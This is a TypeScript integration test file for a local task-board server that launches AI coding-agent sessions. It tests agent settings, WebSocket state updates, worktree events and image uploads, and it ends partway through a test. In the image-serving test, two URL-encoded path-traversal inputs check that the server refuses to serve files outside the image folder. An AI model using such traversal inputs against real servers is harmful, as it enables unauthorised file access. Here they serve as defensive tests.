/**
 * HTTP + WS integration over a temporary copy of fixtures/repo. The `qed` CLI is replaced by an in-process
 * fake Runner (core/context commands live in other modules); `claude` is fixtures/fake-claude.mjs via QED_CLAUDE_BIN.
 */
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import { request as httpRequest } from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import headlessPkg from '@xterm/headless';
import type { Terminal as HeadlessTerminal } from '@xterm/headless';
import { WebSocket } from 'ws';
import type {
  AppState,
  TrustResponse,
  CreateSessionResponse,
  CreateSessionRequest,
  CreateTaskResponse,
  DeleteTaskResponse,
  ErrorResponse,
  HealthResponse,
  LinkWaitResponse,
  ModelsResponse,
  PatchTaskResponse,
  PickRepoResponse,
  ProjectPrefs,
  RecentReposResponse,
  ReleaseRun,
  ServerMessage,
  TaskResponse,
  SessionInfo,
  SettingsResponse,
} from '../shared/api.js';
import { DRAFT_TEXT_MAX, END_REASON_TASK_CLOSED, PINNED_MAX, TASK_TEXT_MAX, agentOf, chatHooks } from '../shared/api.js';
import { commit, git, gitOk, initTestRepo, isRepo } from '../shared/git.js';
import {
  ensureGitignore,
  ensureLayout,
  listRecordsForTask,
  newTask,
  readRecord,
  readSession,
  readTask,
  releaseDir,
  sessionPath,
  setTaskStatus,
  taskPath,
  textSha,
  writeFileAtomic,
  writeRecord,
  writeRelease,
  writeReview,
  worktreePath,
  writeSession,
  writeTask,
} from '../shared/store.js';
import type { RunSelfResult } from '../shared/self.js';
import { TASK_STATUS_LABEL, taskRef } from '../shared/labels.js';
import { mskIso } from '../shared/startat.js';
import { DONE_MARKER_RE, nowIso, type DecisionRecord, type Task } from '../shared/schema.js';
import { STATE_SETTLE_MS } from './app.js';
import { journalFile } from './chat/paths.js';
import { DIAG_WHAT_MAX } from './diag.js';
import { isLiveState } from './graph.js';
import { ModelsService, parseModels } from './models.js';
import { readProjects } from './projects.js';
import type { FolderPicker, PickOptions, PickResult } from './picker.js';
import type { PtyManager } from './pty.js';
import type { Runner } from './runner.js';
import { FakePty } from './chat-testkit.js';
import { resolveServeRoot, startServer, type RunningServer } from './serve.js';
import { copyCachedRepo } from '../../test/helpers/repo.js';
import {
  FIXTURES,
  FAKE_CLAUDE,
  WIN,
  FAKE_LINKS,
  fakeRunner,
  fakePicker,
  connect,
  wsUpgradeStatus,
  isType,
  api,
  strip,
  makeRepo,
  type Fake,
  type FakePicker,
  type Conn,
} from './server-testkit.js';

describe('T-257: launch agents on the board', () => {
  let srv: RunningServer;
  let root: string;
  let runner: Fake;
  const open = (body: CreateSessionRequest) => api<CreateSessionResponse>(srv.url, 'POST', '/api/sessions', body);
  const save = (body: unknown) => api<SettingsResponse>(srv.url, 'PATCH', '/api/settings', body);

  beforeEach(async () => {
    root = makeRepo('qed-launch-agents-');
    runner = fakeRunner();
    vi.stubEnv('QED_HOME', path.join(root, 'board'));
    vi.stubEnv('QED_CLAUDE_HOME', path.join(root, 'claude'));
    vi.stubEnv('QED_PTY_CMD', process.execPath);
    vi.stubEnv('QED_PTY_ARGS', JSON.stringify(['-e', 'process.stdin.resume()']));
    vi.stubEnv('QED_CODEX_BIN', path.join(FIXTURES, 'helpers', 'fake-codex.mjs'));
    vi.stubEnv('QED_AGY_ACP_BIN', path.join(root, 'missing-agy'));
    srv = await startServer({ root, port: 0, runner, pty: new FakePty() as unknown as PtyManager, recentFile: path.join(root, 'board', 'recent.json'), settingsFile: path.join(root, 'board', 'settings.json'), mergeRetryMs: 0, watch: false, log: () => {} });
    // The real open/resume paths choose the driver. Substitute only the external conversation and terminal.
    vi.spyOn(srv.app.agents.get('codex')!, 'spawn').mockImplementation(async (app, project, info, opts) => {
      info.agent = 'codex';
      info.codex_thread = opts.conversation ?? info.session_id;
      info.state = 'ended';
      app.sessions.register(info, project);
      app.persistSession(info);
      return true;
    });
  });

  afterEach(async () => {
    await srv?.close();
    vi.restoreAllMocks();
    vi.unstubAllEnvs();
  });

  it('only installed programs, independent saved rules, malformed choices and cleared rules', async () => {
    const choices = { task_agent: 'codex', analysis_agent: 'claude', project_chat_agent: 'codex', loose_chat_agent: 'claude' };
    expect((await save(choices)).body).toMatchObject({ session_agents: ['claude', 'codex'], settings: choices });
    expect((await save({ analysis_agent: 'other' })).status).toBe(400);
    expect((await save({ task_agent: null, project_chat_agent: 'antigravity' })).status).toBe(400);
    expect((await api<SettingsResponse>(srv.url, 'GET', '/api/settings')).body.settings).toMatchObject(choices);
    expect((await save({ analysis_agent: null })).body.settings).toMatchObject({ ...choices, analysis_agent: null });
    expect(JSON.parse(fs.readFileSync(srv.app.settingsFile, 'utf8'))).not.toHaveProperty('analysis_agent');
    expect((await api(srv.url, 'POST', '/api/sessions', { task: 'T-002', agent: 'other' })).status).toBe(400);
    expect((await open({ task: 'T-002', agent: 'antigravity' })).status).toBe(409);
    expect(runner.calls.filter((args) => args[0] === 'start')).toEqual([]);
    vi.stubEnv('QED_AGY_ACP_BIN', path.join(FIXTURES, 'helpers', 'fake-agy-acp.mjs'));
    const added = await save({ analysis_agent: 'antigravity' });
    expect(added.body).toMatchObject({ session_agents: ['claude', 'codex', 'antigravity'], settings: { analysis_agent: 'antigravity' } });
    vi.stubEnv('QED_AGY_ACP_BIN', path.join(root, 'removed-agy'));
    const analysis = newTask(root, { title: 'Недоступный агент', kind: 'analysis' });
    expect((await open({ task: analysis.id })).status).toBe(409);
    expect(readTask(root, analysis.id).status).toBe('backlog');
  });

  it('project and loose chats follow their actual destination; continuing keeps the conversation', async () => {
    await save({ project_chat_agent: 'codex', loose_chat_agent: 'claude', chat_loose: true });
    const project = (await open({ task: null, loose: false })).body.session;
    expect(project).toMatchObject({ agent: 'codex', cwd: root });
    const loose = (await open({ task: null })).body.session;
    expect(loose.loose).toBe(true);
    expect(agentOf(loose)).toBe('claude');
    await save({ project_chat_agent: null });
    const resumed = (await open({ task: null, resume: project.session_id })).body.session;
    expect(resumed).toMatchObject({ session_id: project.session_id, agent: 'codex', cwd: root });
  });

  it('T-304: explicit one-off agent for a new project or loose chat; refuses unavailable, malformed, or resume', async () => {
    await save({ project_chat_agent: 'claude', loose_chat_agent: 'codex', chat_loose: false });
    const projCodex = await open({ task: null, agent: 'codex' });
    expect(projCodex.status).toBe(201);
    expect(projCodex.body.session).toMatchObject({ task: null, agent: 'codex', cwd: root });
    expect(projCodex.body.session.loose).toBeUndefined();

    await save({ chat_loose: true });
    const looseClaude = await open({ task: null, agent: 'claude' });
    expect(looseClaude.status).toBe(201);
    expect(looseClaude.body.session.loose).toBe(true);
    expect(agentOf(looseClaude.body.session)).toBe('claude');

    const looseCodex = await open({ task: null, loose: true, agent: 'codex' });
    expect(looseCodex.status).toBe(201);
    expect(looseCodex.body.session).toMatchObject({ task: null, loose: true, agent: 'codex' });

    // unavailable agent → 409; malformed agent or resume + agent → 400
    expect((await open({ task: null, agent: 'antigravity' })).status).toBe(409);
    expect((await api(srv.url, 'POST', '/api/sessions', { task: null, agent: 'other' })).status).toBe(400);
    expect((await open({ task: null, resume: projCodex.body.session.session_id, agent: 'claude' })).status).toBe(400);

    // Antigravity becomes available → explicit launch works and does not alter saved rules
    vi.stubEnv('QED_AGY_ACP_BIN', path.join(FIXTURES, 'helpers', 'fake-agy-acp.mjs'));
    vi.spyOn(srv.app.agents.get('antigravity')!, 'spawn').mockImplementation(async (app, project, info, opts) => {
      info.agent = 'antigravity';
      info.agy_session = opts.conversation ?? info.session_id;
      info.state = 'ended';
      app.sessions.register(info, project);
      app.persistSession(info);
      return true;
    });
    const projAgy = await open({ task: null, loose: false, agent: 'antigravity' });
    expect(projAgy.status).toBe(201);
    expect(projAgy.body.session).toMatchObject({ task: null, agent: 'antigravity', cwd: root });
    expect((await api<SettingsResponse>(srv.url, 'GET', '/api/settings')).body.settings).toMatchObject({
      project_chat_agent: 'claude',
      loose_chat_agent: 'codex',
    });
  });

  it('a paused conversation keeps its agent; an explicit change starts a fresh conversation on the same card', async () => {
    const task = newTask(root, { title: 'Проверить запуск' }).id;
    await save({ task_agent: 'codex' });
    const first = (await open({ task })).body.session;
    expect(first.agent).toBe('codex');
    setTaskStatus(root, task, 'backlog');
    await save({ task_agent: 'claude' });
    expect((await open({ task })).body.session).toMatchObject({ session_id: first.session_id, agent: 'codex' });
    setTaskStatus(root, task, 'backlog');
    await save({ task_agent: 'codex' });
    const other = (await open({ task, agent: 'claude' })).body.session;
    expect(agentOf(other)).toBe('claude');
    expect(other.session_id).not.toBe(first.session_id);
    expect(readTask(root, task)).toMatchObject({ status: 'doing', sessions: [first.session_id, other.session_id] });
    expect((await open({ task, agent: 'codex' })).status).toBe(409);
    expect((await open({ task, agent: 'claude' })).status).toBe(200);
    expect((await api<SettingsResponse>(srv.url, 'GET', '/api/settings')).body.settings.task_agent).toBe('codex');
  });

  it('analysis chosen by a pending link search, two boards opening the same card with different agents', async () => {
    await save({ analysis_agent: 'codex' });
    const task = newTask(root, { title: 'Выяснить причину' }).id;
    let release!: () => void;
    runner.linkGate = new Promise<void>((resolve) => (release = resolve));
    runner.linkKind = 'analysis';
    srv.app.startLink(task);
    try {
      const waiting = vi.spyOn(srv.app, 'waitLink');
      const opening = srv.app.openSession({ task });
      expect(waiting).toHaveBeenCalled();
      const also = srv.app.openSession({ task, agent: 'claude' });
      release();
      await expect(also).rejects.toThrow(/Сессия уже открыта в Codex/);
      expect((await opening).session.agent).toBe('codex');
      expect(runner.calls.filter((args) => args[0] === 'start')).toHaveLength(1);
    } finally {
      release();
    }
  });
});

describe('T-054: «устарела» in the background', () => {
  it('a state never waits for git: the flag a commit to main brings comes after it, as a `record`', async () => {
    const root = makeRepo('qed-устарела-');
    fs.mkdirSync(path.join(root, 'src', 'shared'), { recursive: true });
    fs.writeFileSync(path.join(root, 'src', 'shared', 'store.ts'), '1\n');
    commit(root, 'T-001: Хранилище [D-2026-10-15-T001]');
    const srv = await startServer({
      root,
      port: 0,
      runner: fakeRunner(),
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
      watch: false,
    });
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    try {
      const first = await c.waitFor(isType('state'));
      expect(first.state.repo).toMatchObject({ branch: 'main' });
      expect(first.state.records.find((r) => r.id === 'D-2026-10-15-T001')).toMatchObject({ stale: false });
      await srv.app.staleSettled();
      // the file changes after the record's commit: the next state still says what the last pass knew …
      fs.writeFileSync(path.join(root, 'src', 'shared', 'store.ts'), '2\n');
      commit(root, 'хранилище поменялось');
      srv.app.broadcastState();
      const next = await c.waitFor(isType('state'));
      expect(next.state.records.find((r) => r.id === 'D-2026-10-15-T001')).toMatchObject({ stale: false });
      // … and the pass that state asked for tells the boards the new flag
      const rec = await c.waitFor((m): m is Extract<ServerMessage, { type: 'record' }> => m.type === 'record' && m.record.id === 'D-2026-10-15-T001');
      expect(rec.record).toMatchObject({ stale: true, title: first.state.records.find((r) => r.id === 'D-2026-10-15-T001')!.title });
      const { body } = await api<AppState>(srv.url, 'GET', '/api/state');
      expect(body.records.find((r) => r.id === 'D-2026-10-15-T001')).toMatchObject({ stale: true });
    } finally {
      c.close();
      await srv.close();
    }
  });
});

describe('T-080: the end of `qed done` reaches the boards as one state', () => {
  it('a task worktree deleted with all its cards and records: one `state`, no `task` per card', async () => {
    const root = makeRepo('qed-одно-состояние-');
    const records = path.join(root, '.qed', 'decisions');
    const src = fs.readFileSync(path.join(records, 'D-2026-10-15-T001.md'), 'utf8');
    // a project with a history: dozens of records in every worktree
    for (let i = 10; i < 50; i++) fs.writeFileSync(path.join(records, `D-2026-10-20-T0${i}.md`), src.replaceAll('D-2026-10-15-T001', `D-2026-10-20-T0${i}`).replaceAll('T-001', `T-0${i}`));
    commit(root, 'записи');
    const wt = path.join(root, '.qed', 'wt', 'T-002');
    const add = spawnSync('git', ['worktree', 'add', '-q', '-b', 'qed/T-002', wt], { cwd: root, encoding: 'utf8', windowsHide: true });
    expect(add.status, add.stderr).toBe(0);
    const srv = await startServer({
      root,
      port: 0,
      runner: fakeRunner(),
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
    });
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    try {
      await c.waitFor(isType('state'));
      // Confirm chokidar is actively watching the worktree before starting the removal burst.
      const probeFile = path.join(wt, '.qed', 'tasks', 'T-002.md');
      const probeOrig = fs.readFileSync(probeFile, 'utf8');
      fs.writeFileSync(probeFile, `${probeOrig}\nprobe\n`);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-002', 5_000);
      fs.writeFileSync(probeFile, probeOrig);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-002', 5_000);
      const mark = c.all.length;
      const rm = spawnSync('git', ['worktree', 'remove', '--force', wt], { cwd: root, encoding: 'utf8', windowsHide: true });
      expect(rm.status, rm.stderr).toBe(0);
      const last = await c.waitFor(isType('state'), 5_000);
      expect(last.state.records.length).toBeGreaterThanOrEqual(42);
      // the burst settles: nothing more comes for it
      await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      const after = c.all.slice(mark).map((m) => m.type);
      expect(after.filter((t) => t === 'state')).toHaveLength(1);
      expect(after.filter((t) => t === 'task')).toEqual([]);
    } finally {
      c.close();
      await srv.close();
    }
  });

  it('T-208: a worktree filled with copies of every card and record — the boards hear nothing they have, an event reads its own file only', async () => {
    const root = makeRepo('qed-копии-');
    const records = path.join(root, '.qed', 'decisions');
    const tasks = path.join(root, '.qed', 'tasks');
    const src = fs.readFileSync(path.join(records, 'D-2026-10-15-T001.md'), 'utf8');
    const card = fs.readFileSync(path.join(tasks, 'T-002.md'), 'utf8');
    for (let i = 10; i < 50; i++) fs.writeFileSync(path.join(records, `D-2026-10-20-T0${i}.md`), src.replaceAll('D-2026-10-15-T001', `D-2026-10-20-T0${i}`).replaceAll('T-001', `T-0${i}`));
    for (let i = 10; i < 50; i++) fs.writeFileSync(path.join(tasks, `T-0${i}.md`), card.replaceAll('T-002', `T-0${i}`));
    commit(root, 'записи и карточки');
    const wt = path.join(root, '.qed', 'wt', 'T-002');
    const add = spawnSync('git', ['worktree', 'add', '-q', '-b', 'qed/T-002', wt], { cwd: root, encoding: 'utf8', windowsHide: true });
    expect(add.status, add.stderr).toBe(0);
    const srv = await startServer({
      root,
      port: 0,
      runner: fakeRunner(),
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
    });
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    // where each stat came from: a run over the limit (once in the full suite, 18.11: 2 463 against 131 alone) says who
    // read the files, instead of a bare number. Only the files of this project count: the spy is on the process's `fs`,
    // and a full run has other servers alive in the worker (another file's, not closed) — their passes over their own
    // projects (the merge queue, the deferred starts: 43 passes × 42 cards in the window, 22.11) are no reads of this one
    const realStat = fs.statSync;
    const sites: string[] = [];
    const mine = (f: unknown) => {
      const p = path.resolve(typeof f === 'string' ? f : f instanceof URL ? fileURLToPath(f) : String(f));
      return (process.platform === 'win32' ? p.toLowerCase() : p).startsWith(process.platform === 'win32' ? root.toLowerCase() : root);
    };
    let others = 0;
    const stat = vi.spyOn(fs, 'statSync').mockImplementation(((...a: Parameters<typeof fs.statSync>) => {
      if (!mine(a[0])) {
        others++;
        return realStat(...a);
      }
      const frames = (new Error().stack ?? '').split('\n').slice(2);
      sites.push(
        frames
          .map((l) => /(?:at (\S+) )?\(?.*?[\\/](src[\\/][^:]+):\d+:\d+\)?$/.exec(l.trim()))
          .filter((m): m is RegExpExecArray => !!m)
          .slice(0, 9)
          .map((m) => `${m[1] ?? '?'} ${m[2].replace(/\\/g, '/')}`)
          .join(' < '),
      );
      return realStat(...a);
    }) as typeof fs.statSync);
    const whoStatted = () =>
      [...sites.reduce((h, s) => h.set(s, (h.get(s) ?? 0) + 1), new Map<string, number>())]
        .sort((a, b) => b[1] - a[1])
        .slice(0, 8)
        .map(([s, n]) => `${n} × ${s}`)
        .join('\n');
    try {
      await c.waitFor(isType('state'));
      // Confirm chokidar is actively watching the worktree before rewriting its files.
      const probeFile = path.join(wt, '.qed', 'tasks', 'T-002.md');
      const probeOrig = fs.readFileSync(probeFile, 'utf8');
      fs.writeFileSync(probeFile, `${probeOrig}\nprobe\n`);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-002', 5_000);
      fs.writeFileSync(probeFile, probeOrig);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-002', 5_000);
      const mark = c.all.length;
      stat.mockClear();
      sites.length = 0;
      others = 0;
      // what `git worktree add` does to a folder already followed: every card and record written there again, the same
      const wtRecords = path.join(wt, '.qed', 'decisions');
      const wtTasks = path.join(wt, '.qed', 'tasks');
      for (const f of fs.readdirSync(wtRecords)) fs.writeFileSync(path.join(wtRecords, f), fs.readFileSync(path.join(records, f)));
      for (const f of fs.readdirSync(wtTasks)) if (f !== 'T-002.md') fs.writeFileSync(path.join(wtTasks, f), fs.readFileSync(path.join(tasks, f)));
      // a record only the worktree has is news
      fs.writeFileSync(path.join(wtRecords, 'D-2026-11-07-T002.md'), src.replaceAll('D-2026-10-15-T001', 'D-2026-11-07-T002').replaceAll('T-001', 'T-002'));
      const news = await c.waitFor((m): m is Extract<ServerMessage, { type: 'record' }> => m.type === 'record' && m.record.id === 'D-2026-11-07-T002', 5_000);
      expect(news.record.task).toBe('T-002');
      await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      const after = c.all.slice(mark);
      expect(after.filter((m) => m.type === 'record').map((m) => (m as Extract<ServerMessage, { type: 'record' }>).record.id)).toEqual(['D-2026-11-07-T002']);
      expect(after.filter((m) => m.type === 'task')).toEqual([]);
      // ~85 events: a stat or two of the event's own file per checkout each, not one of every file (85 × 180 before)
      expect(sites.length, `сообщения после записи: ${after.map((m) => m.type).join(', ')}\nчужих файлов: ${others}\nкто читал:\n${whoStatted()}`).toBeLessThan(2_000);
    } finally {
      stat.mockRestore();
      c.close();
      await srv.close();
    }
  });

  it('T-227: a closed card with its links in fields comes in the state without its body; GET /api/tasks/:id brings it; an unchanged card sends nothing', async () => {
    const root = makeRepo('qed-тела-');
    const tasks = path.join(root, '.qed', 'tasks');
    const t1 = fs.readFileSync(path.join(tasks, 'T-001.md'), 'utf8').replace('merge: none\n', 'merge: none\nlink_reasons:\n  T-002: хранилище → сессии на нём\n');
    fs.writeFileSync(path.join(tasks, 'T-001.md'), t1);
    // a closed card from before link_reasons: its «Связи» lines stay in the state with the body
    const t4 = fs.readFileSync(path.join(tasks, 'T-001.md'), 'utf8').replaceAll('T-001', 'T-004').replace(/link_reasons:\n {2}T-002: [^\n]*\n/, '').replace('## Связи\n', '## Связи\n- связана с T-002 «Сессии» — старая строка\n');
    fs.writeFileSync(path.join(tasks, 'T-004.md'), t4);
    commit(root, 'закрытые карточки');
    const srv = await startServer({
      root,
      port: 0,
      runner: fakeRunner(),
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
    });
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    try {
      const first = await c.waitFor(isType('state'));
      const byId = new Map(first.state.tasks.map((t) => [t.id, t]));
      expect(byId.get('T-001')).toMatchObject({ status: 'done', body: '', body_cut: true, link_reasons: { 'T-002': 'хранилище → сессии на нём' } });
      expect(byId.get('T-004')?.body).toContain('старая строка');
      expect(byId.get('T-004')?.body_cut).toBeUndefined();
      // the queue and work keep their bodies
      for (const id of ['T-002', 'T-003']) expect(byId.get(id)?.body_cut, id).toBeUndefined();
      expect(byId.get('T-002')?.body.length).toBeGreaterThan(0);
      const http = await api<AppState>(srv.url, 'GET', '/api/state');
      expect(http.body.tasks.find((t) => t.id === 'T-001')).toMatchObject({ body: '', body_cut: true });
      // the whole card for the panel
      const card = await api<TaskResponse>(srv.url, 'GET', `/api/tasks/T-001?repo=${encodeURIComponent(root)}`);
      expect(card.status).toBe(200);
      expect(card.body.task.body).toContain('Решить, где и как хранить карточки');
      expect(card.body.task.body_cut).toBeUndefined();
      expect((await api(srv.url, 'GET', `/api/tasks/T-001?repo=${encodeURIComponent(path.join(root, 'другой'))}`)).status).toBe(409);
      expect((await api(srv.url, 'GET', '/api/tasks/T-099')).status).toBe(404);
      expect((await api(srv.url, 'GET', '/api/tasks/abc')).status).toBe(400);
      // Confirm chokidar is watching `.qed/tasks` before asserting unchanged writes emit nothing.
      const probePath = path.join(tasks, 'T-002.md');
      const probeOrig = fs.readFileSync(probePath, 'utf8');
      fs.writeFileSync(probePath, `${probeOrig}\nprobe\n`);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-002', 5_000);
      fs.writeFileSync(probePath, probeOrig);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-002', 5_000);
      // an event of the closed card that changes nothing: no `task` with its body to the boards
      const mark = c.all.length;
      fs.writeFileSync(path.join(tasks, 'T-001.md'), t1);
      await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      expect(c.all.slice(mark).filter((m) => m.type === 'task')).toEqual([]);
      // a change of it does go, whole
      fs.writeFileSync(path.join(tasks, 'T-001.md'), t1.replace('Решить, где', 'Решить заново, где'));
      const changed = await c.waitFor((m): m is Extract<ServerMessage, { type: 'task' }> => m.type === 'task' && m.task.id === 'T-001', 5_000);
      expect(changed.task.body).toContain('Решить заново');
    } finally {
      c.close();
      await srv.close();
    }
  });

  it('T-208: back to a project — its «устарела» flags in the first state at once: no pass, no second state', async () => {
    const make = (name: string) => {
      const root = makeRepo(name);
      fs.mkdirSync(path.join(root, 'src', 'shared'), { recursive: true });
      fs.writeFileSync(path.join(root, 'src', 'shared', 'store.ts'), '1\n');
      commit(root, 'T-001: Хранилище [D-2026-10-15-T001]');
      fs.writeFileSync(path.join(root, 'src', 'shared', 'store.ts'), '2\n');
      commit(root, 'хранилище поменялось');
      return root;
    };
    const a = make('qed-туда-');
    const b = make('qed-обратно-');
    const srv = await startServer({
      root: a,
      port: 0,
      runner: fakeRunner(),
      staticDir: null,
      recentFile: path.join(path.dirname(a), `${path.basename(a)}-recent.json`),
      settingsFile: path.join(path.dirname(a), `${path.basename(a)}-settings.json`),
      log: () => undefined,
      watch: false,
    });
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    const flag = (m: Extract<ServerMessage, { type: 'state' }>) => m.state.records.find((r) => r.id === 'D-2026-10-15-T001')?.stale;
    const states = () => c.all.filter((m): m is Extract<ServerMessage, { type: 'state' }> => m.type === 'state');
    try {
      await c.waitFor(isType('state'));
      await srv.app.staleSettled();
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'record' }> => m.type === 'record' && m.record.stale);
      for (const to of [b, a]) {
        expect((await api(srv.url, 'POST', '/api/repos', { path: to })).status).toBe(200);
        await srv.app.staleSettled();
        await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      }
      // the first visit of B: false until its pass; back in A — the flag A's pass found, at once, and nothing after it
      const last = states().at(-1)!;
      expect(last.state.repo?.root).toBe(a);
      expect(flag(last)).toBe(true);
      const mark = c.all.length;
      srv.app.broadcastState();
      await c.waitFor(isType('state'));
      await srv.app.staleSettled();
      await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      expect(c.all.slice(mark).map((m) => m.type).filter((t) => t === 'state' || t === 'record')).toEqual(['state']);
    } finally {
      c.close();
      await srv.close();
    }
  });

  it('asks of a burst come as one state, a direct state takes a pending one along', async () => {
    const root = makeRepo('qed-пачка-');
    const srv = await startServer({
      root,
      port: 0,
      runner: fakeRunner(),
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
      watch: false,
    });
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    try {
      await c.waitFor(isType('state'));
      await srv.app.staleSettled();
      const count = () => c.all.filter((m) => m.type === 'state').length;
      const before = count();
      for (let i = 0; i < 50; i++) srv.app.scheduleState();
      await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      expect(count()).toBe(before + 1);
      srv.app.scheduleState();
      srv.app.broadcastState();
      await new Promise((r) => setTimeout(r, STATE_SETTLE_MS + 300));
      expect(count()).toBe(before + 2);
    } finally {
      c.close();
      await srv.close();
    }
  });
});

describe('T-094: pictures of a new task', () => {
  const PNG = Buffer.from('89504e470d0a1a0a0000000d4948445200000001', 'hex');
  const JPG = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46]);
  const b64 = (b: Buffer) => b.toString('base64');
  const serve = (root: string, runner: Runner = fakeRunner()) =>
    startServer({
      root,
      port: 0,
      runner,
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
      watch: false,
    });

  it('kept in .qed/images/T-NNN of the project (out of git), told by WS and the state, served one by one', async () => {
    const root = makeRepo('qed-картинки-');
    const srv = await serve(root);
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    try {
      await c.waitFor(isType('state'));
      const r = await api<CreateTaskResponse>(srv.url, 'POST', '/api/tasks', { text: 'Кнопка уехала вправо', noAi: true, images: [b64(PNG), b64(JPG)] });
      expect(r.status, r.text).toBe(200);
      const id = r.body.task.id;
      expect(r.body.images).toEqual(['1.png', '2.jpg']);
      expect(r.body.images_error).toBeUndefined();
      const dir = path.join(root, '.qed', 'images', id);
      expect(fs.readFileSync(path.join(dir, '1.png'))).toEqual(PNG);
      expect(fs.readFileSync(path.join(dir, '2.jpg'))).toEqual(JPG);
      expect(fs.readFileSync(path.join(root, '.qed', 'images', '.gitignore'), 'utf8')).toBe('*\n');
      const git = spawnSync('git', ['status', '--porcelain', '--untracked-files=all', '--', '.qed/images'], { cwd: root, encoding: 'utf8', windowsHide: true });
      expect(git.stdout).toBe('');
      const told = await c.waitFor((m): m is Extract<ServerMessage, { type: 'task-images' }> => m.type === 'task-images' && m.task === id);
      expect(told.files).toEqual(['1.png', '2.jpg']);
      expect((await api<AppState>(srv.url, 'GET', '/api/state')).body.images).toEqual([{ task: id, files: ['1.png', '2.jpg'] }]);

      const img = await fetch(`${srv.url}/api/tasks/${id}/images/2.jpg`);
      expect(img.status).toBe(200);
      expect(img.headers.get('content-type')).toBe('image/jpeg');
      expect(img.headers.get('cache-control')).toBe('private, max-age=604800');
      expect(Buffer.from(await img.arrayBuffer())).toEqual(JPG);
      // nothing but a picture of a task is reachable by this path
      expect((await fetch(`${srv.url}/api/tasks/${id}/images/3.png`)).status).toBe(404);
      expect((await fetch(`${srv.url}/api/tasks/${id}/images/.gitignore`)).status).toBe(404);
      expect((await fetch(`${srv.url}/api/tasks/${id}/images/..%2F..%2Fconfig.yaml`)).status).toBe(404);
      expect((await fetch(`${srv.url}/api/tasks/..%2Fwt/images/1.png`)).status).toBe(400);
      expect((await fetch(`${srv.url}/api/tasks/${id}/images/1.png`, { method: 'DELETE' })).status).toBe(405);
      // a task without pictures sends none and is not listed
      const plain = await api<CreateTaskResponse>(srv.url, 'POST', '/api/tasks', { text: 'Без картинок', noAi: true });
      expect(plain.body.images).toBeUndefined();
      expect((await api<AppState>(srv.url, 'GET', '/api/state')).body.images).toEqual([{ task: id, files: ['1.png', '2.jpg'] }]);
    } finally {
      c.close();
      await srv.close();
    }
  });

  it('a picture the server would not take refuses the request before the card is made', async () => {
    const root = makeRepo('qed-картинки-отказ-');
    const fake = fakeRunner();
    const srv = await serve(root, fake);
    try {
      const bmp = await api<ErrorResponse>(srv.url, 'POST', '/api/tasks', { text: 'Снимок в bmp', noAi: true, images: [b64(PNG), b64(Buffer.from('BM6\u0000\u0000\u0000'))] });
      expect(bmp.status).toBe(400);
      expect(bmp.body.error).toBe('картинка 2: это не png, jpeg, gif или webp');
      const many = await api<ErrorResponse>(srv.url, 'POST', '/api/tasks', { text: 'Девять снимков', noAi: true, images: Array.from({ length: 9 }, () => b64(PNG)) });
      expect(many.status).toBe(400);
      expect(many.body.error).toBe('картинок больше 8 — убери лишние');
      expect((await api(srv.url, 'POST', '/api/tasks', { text: 'Не список', noAi: true, images: 'abc' })).status).toBe(400);
      expect(fake.calls.some((a) => a[0] === 'new')).toBe(false);
      expect(fs.existsSync(path.join(root, '.qed', 'images'))).toBe(false);
    } finally {
      await srv.close();
    }
  });

  it('a disk that refuses the pictures costs them, not the card: it is made, the answer says why', async () => {
    const root = makeRepo('qed-картинки-диск-');
    // a file where the folder of pictures should be
    fs.writeFileSync(path.join(root, '.qed', 'images'), 'не папка');
    const srv = await serve(root);
    try {
      const r = await api<CreateTaskResponse>(srv.url, 'POST', '/api/tasks', { text: 'Картинка не легла', noAi: true, images: [b64(PNG)] });
      expect(r.status, r.text).toBe(200);
      expect(r.body.task.title).toBe('Картинка не легла');
      expect(r.body.images).toEqual([]);
      expect(r.body.images_error).toMatch(/^картинки не сохранились: /);
